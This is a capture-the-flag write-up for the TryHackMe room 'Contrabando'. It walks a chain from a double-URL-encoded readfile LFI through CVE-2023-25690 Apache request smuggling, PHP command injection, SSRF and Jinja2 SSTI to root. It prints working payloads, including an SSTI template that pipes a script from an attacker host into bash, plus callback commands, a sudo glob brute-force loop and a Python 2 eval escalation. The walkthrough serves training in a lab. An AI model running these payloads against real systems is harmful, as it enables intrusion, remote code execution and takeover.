---
title: "TryHackMe Contrabando: Double-Encoded LFI to Smuggled RCE"
date: 2026-12-06T18:25:00+05:30
lastmod: 2026-12-06T18:25:00+05:30
author: Animesh Roy
avatar: /img/avatar.jpeg
authorlink: https://anir0y.in
featureimage: img/thm-contrabando/00-thumbnail.png

categories:
  - TryHackMe
tags:
  - tryhackme
  - thm
  - rooms
  - LFI
  - SSRF
  - request smuggling
  - CVE-2023-25690
  - SSTI
  - Apache
  - PHP
  - privilege escalation

draft: false
description: "TryHackMe Contrabando walkthrough: a double URL-encoded readfile LFI smuggled past an Apache proxy, then CVE-2023-25690 request smuggling, SSRF and SSTI to root."
---

| <script src="https://tryhackme.com/badge/434937"></script>| <a class="twitter-follow-button" href="https://twitter.com/anir0y" data-size="large"> Follow @anir0y<a>|
|---|---|
|Contrabando |![Contrabando room icon](https://cdn-images.tryhackme.com/room-icons/618b3fa52f0acc0061fb0172-1720546831764)|

Contrabando is a Hard challenge room whose whole personality is in its name: smuggling. The front door is a tiny file-reader that looks like a textbook Local File Inclusion, but an Apache reverse proxy sits in front and normalises everything you throw at it. Getting past that proxy, and then past it a second time to turn a read-only bug into code execution, is the entire puzzle. If you enjoyed the straight traversal in [Lo-Fi](/post/thm-room-lofi/) or the LFI-to-root path in [Red](/post/thm-room-red/), this one is the same family with two extra locks on the door.

The chain end to end: double URL-encode a `readfile()` LFI to smuggle traversal and stream wrappers past the proxy, use that same trick for SSRF, read the source of a hidden `gen.php` that has a command injection you can only reach with a POST, use CVE-2023-25690 Apache request smuggling to deliver that POST, then pivot through an internal URL-fetcher (PycURL SSRF plus Jinja2 SSTI) onto the host as `hansolo`, and finish with two sudo misconfigurations to root.

## Task 1: Enumeration and the double-encoded LFI

A full port scan shows only SSH and a web server. The banner reads `Apache/2.4.55 (Unix)`, which becomes important later.

```
  # nmap -sC -sV -p22,80 <target>
22/tcp open  ssh     OpenSSH 8.2p1 Ubuntu
80/tcp open  http    Apache httpd 2.4.55 ((Unix))
```

The site is a "coming soon" page linking to `/page/home.html`. Requesting `/page/` on its own leaks the backing script through a PHP warning:

```
  # curl -s http://<target>/page/
Warning: readfile(): Filename cannot be empty in /var/www/html/index.php on line 5
```

So `/page/X` is routed into `readfile()`. Because `readfile()` prints a file's bytes without executing them, requesting the script itself returns its own source:

```php
$page = $_GET['page'];
if (isset($page)) {
    readfile($page);
} else {
    header('Location: /index.php?page=home.html');
}
```

Plain traversal fails. `/page/../../../etc/passwd` is resolved by Apache before PHP ever sees it, and `%2f` is rejected outright. The giveaway is this pair of responses:

```
  # /page//etc/passwd        -> readfile(etc/passwd)      (slashes merged, relative)
  # /page/%252e%252e%252fx    -> readfile(../x)            (one extra level survived)
```

Double URL-encoding is the smuggle. The front Apache decodes `%25` once while matching its rewrite, drops the value into a query string, and PHP's `$_GET` decodes it a second time. So `%252e%252e%252f` becomes `../` by the time `readfile()` runs. With three levels (the working directory is `/var/www/html`), the read lands anywhere:

```
  # curl -s 'http://<target>/page/%252fetc%252fpasswd'
root:x:0:0:root:/root:/bin/bash
...
www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin
```

The same double-encode preserves `//`, so PHP stream wrappers work too. `php://filter` reads source, and `http://` turns the bug into SSRF (confirmed with `data://` returning a literal string). That SSRF reach matters because the real target is not on this container at all.

{{< ad >}}

## Task 1 continued: finding gen.php and smuggling a POST into it

Fuzzing the web root (filtering out the `readfile()` error responses) turns up a second script, `gen.php`, whose source the LFI hands over:

```php
function generateRandomPassword($length) {
    $password = exec("tr -dc 'a-zA-Z0-9' < /dev/urandom | head -c " . $length);
    return $password;
}
if(isset($_POST['length'])){
    $length = $_POST['length'];
    $randomPassword = generateRandomPassword($length);
    echo $randomPassword;
}
```

`$length` goes straight into `exec()`, so `length=1; <command>;` is command injection. The catch: it only fires on a **POST**, and a `readfile()` SSRF can only issue GET requests. PHP also sanitises CR and LF in its http wrapper, so you cannot smuggle a POST through the SSRF itself.

The way in is the proxy. The front Apache 2.4.55 uses a `mod_proxy` rewrite that appends attacker input into the upstream request, which is exactly CVE-2023-25690. Because I send the raw bytes to the front myself, I can inject real CRLF into the request line and split it into a second, smuggled request. The payload goes after `/page/` with `%20` for spaces and `%0D%0A` for CRLF, decoded here for clarity:

```
  # GET /index.php?page=gen.php HTTP/1.1   (first, legitimate request)
  # Host: localhost
  #
  # POST /gen.php HTTP/1.1                  (smuggled second request)
  # Host: localhost
  # Content-Length: 29
  # Content-Type: application/x-www-form-urlencoded
  #
  # length=1; <command>;
```

The `Content-Length` has to match the body exactly. A callback confirms blind RCE as `www-data`:

```
  # smuggled: length=1; curl <attackbox>:9999/RCE_CONFIRMED;
Connection received on <target>
GET /RCE_CONFIRMED HTTP/1.1
User-Agent: curl/7.74.0
```

A useful trick for a blind, read-only-friendly channel: have the injected command write output to `/tmp`, then read it back with the LFI (avoid `>` and `&` in the URL, use `| tee` instead).

## Task 1 continued: internal SSRF, PycURL file:// and SSTI to the host

From the `www-data` foothold, the container's gateway (`172.18.0.1`) runs a Flask app on port 5000, "Website Display", that fetches a URL you POST in `website_url`. It fetches with PycURL, which happily accepts `file://`, and it runs on the host as the user `hansolo`:

```
  # curl -s -X POST -d website_url=file:///etc/passwd http://172.18.0.1:5000/
root:x:0:0:root:/root:/bin/bash
hansolo:x:1000:1000::/home/hansolo:/bin/bash
```

Better still, the app formats fetched content through `render_template_string()`, so anything it fetches is rendered as a Jinja2 template. Host a template that executes a command and point the app at it. I used it to drop my SSH key into hansolo's `authorized_keys` for a stable shell:

```
  # ssti.html (fetched by the app, rendered as Jinja2)
{% for x in ().__class__.__base__.__subclasses__() %}{% if "warning" in x.__name__ %}{{x()._module.__builtins__['__import__']('os').popen("curl -s http://<attackbox>/k.sh|bash").read()}}{% endif %}{% endfor %}
```

Trigger it through the same `www-data` command injection:

```
  # curl -s -X POST -d website_url=http://<attackbox>/ssti.html http://172.18.0.1:5000/
```

With the key in place, `ssh hansolo@<target>` lands a real shell. The first flag sits in the home directory, world-readable:

```
  # cat /home/hansolo/hansolo_userflag.txt
THM{Th3_BeST_SmuGGl3R_In_Da_GalaXy}
```

The first flag is **`THM{Th3_BeST_SmuGGl3R_In_Da_GalaXy}`**.

## Task 1 continued: hansolo to root

`sudo -l` offers two roads:

```
  (root) NOPASSWD: /usr/bin/bash /usr/bin/vault
  (root) /usr/bin/python* /opt/generator/app.py
```

The `vault` script compares a stored password against your input with an **unquoted** right-hand side, which makes the input a glob pattern rather than a literal:

```bash
content=$(/usr/bin/cat "$file_to_check")   # /root/password
read -s -p "Enter the required input: " user_input
if [[ $content == $user_input ]]; then ...
```

Entering `*` matches anything and prints `/root/secrets` (a Star Wars trivia decoy). The useful move is to brute `/root/password` one character at a time: `A*`, `B*`, `Aa*`, and so on, watching for `Password matched!`. A short loop recovers it (shown redacted):

```
  # loop: printf '<known><char>*' | sudo /usr/bin/bash /usr/bin/vault
known=E
known=EQ
...
DONE RECOVERED=[EQu5********]
```

That value is hansolo's password, which unlocks the second sudo rule. `app.py` reads input with Python 2's `input()`, which **evaluates** what you type. Running it under `python2` and feeding the eval prompt a payload gives a root command:

```
  # printf '<password>\n12\n__import__("os").system("id; cat /root/root.txt")\n' \
  #   | sudo -S /usr/bin/python2 /opt/generator/app.py
uid=0(root) gid=0(root) groups=0(root)
THM{All_AbouT_PassW0rds}
```

The second flag is **`THM{All_AbouT_PassW0rds}`**.

## Two takeaways

- Double URL-encoding is the single idea that unlocks this box twice. Once to slip traversal and wrappers past a normalising proxy into `readfile()`, and conceptually again at the proxy layer where real CRLF, injected before PHP can sanitise it, splits one request into two. When a front proxy "fixes" your payload, ask what gets decoded, and how many times.
- A read-only primitive is not a dead end. `readfile()` cannot POST or execute, but it gives SSRF, which finds `gen.php`, which (via request smuggling) gives execution, which reaches an internal fetcher whose `file://` and SSTI do the real damage. Each weak link only mattered because the one before it handed over the next.

Room solved 100%: 1 task, 2 answers.
